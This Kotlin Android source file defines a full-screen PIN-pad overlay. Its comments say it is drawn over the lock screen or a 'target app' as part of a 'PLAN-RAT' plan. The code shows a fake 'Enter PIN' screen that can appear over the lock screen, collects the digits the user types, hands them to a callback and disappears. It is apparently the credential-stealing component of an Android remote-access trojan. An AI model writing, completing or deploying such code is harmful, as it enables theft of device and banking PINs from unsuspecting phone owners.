package id.nova2.agent.overlay

import android.content.Context
import android.graphics.Color
import android.graphics.PixelFormat
import android.view.Gravity
import android.view.WindowManager
import android.widget.GridLayout
import android.widget.LinearLayout
import android.widget.TextView

/**
 * Full-screen PIN pad overlay shown over the keyguard / target app (PLAN-RAT R2).
 * Digits accumulate in a buffer; OK emits [onResult] with the value and hides.
 * Main thread only.
 */
class PinPadOverlay(private val ctx: Context, private val onResult: (String) -> Unit) {

    private val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
    private var root: LinearLayout? = null
    private var dotsView: TextView? = null
    private var titleView: TextView? = null
    private val buf = StringBuilder()

    val visible: Boolean get() = root != null

    private fun lp() = WindowManager.LayoutParams(
        WindowManager.LayoutParams.MATCH_PARENT,
        WindowManager.LayoutParams.MATCH_PARENT,
        WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
            WindowManager.LayoutParams.FLAG_FULLSCREEN or
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
            0x00080000, // FLAG_SHOW_WHEN_LOCKED (deprecated but still honoured for overlays)
        PixelFormat.TRANSLUCENT,
    ).apply { gravity = Gravity.TOP or Gravity.START }

    fun show(title: String = "Enter PIN") {
        if (root != null) {
            titleView?.text = title
            return
        }
        val rootL = LinearLayout(ctx).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(Color.BLACK)
            setPadding(48, 64, 48, 64)
        }
        val tv = TextView(ctx).apply {
            textSize = 22f; setTextColor(Color.WHITE); gravity = Gravity.CENTER; text = title
        }
        val dots = TextView(ctx).apply {
            textSize = 28f; setTextColor(Color.WHITE); gravity = Gravity.CENTER; text = ""
        }
        val grid = GridLayout(ctx).apply {
            columnCount = 3; rowCount = 4
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT,
            )
        }
        val keys = listOf("1", "2", "3", "4", "5", "6", "7", "8", "9", "C", "0", "OK")
        for (k in keys) {
            val b = TextView(ctx).apply {
                text = k
                textSize = 26f
                setTextColor(Color.WHITE)
                gravity = Gravity.CENTER
                setPadding(8, 8, 8, 8)
                layoutParams = GridLayout.LayoutParams().apply {
                    width = 220; height = 130
                    columnSpec = GridLayout.spec(GridLayout.UNDEFINED, 1f)
                }
                setOnClickListener { press(k) }
            }
            grid.addView(b)
        }
        rootL.addView(tv)
        rootL.addView(dots)
        rootL.addView(grid)
        root = rootL
        dotsView = dots
        titleView = tv
        try {
            wm.addView(rootL, lp())
        } catch (_: Throwable) {
            root = null
        }
    }

    private fun press(k: String) {
        when (k) {
            "C" -> buf.delete(0, buf.length)
            "OK" -> {
                val v = buf.toString()
                buf.delete(0, buf.length)
                dotsView?.text = ""
                onResult(v)
                hide()
                return
            }
            else -> if (buf.length < 12) buf.append(k)
        }
        dotsView?.text = "•".repeat(buf.length)
    }

    fun hide() {
        val r = root ?: return
        root = null
        try {
            wm.removeViewImmediate(r)
        } catch (_: Throwable) {
        }
    }
}
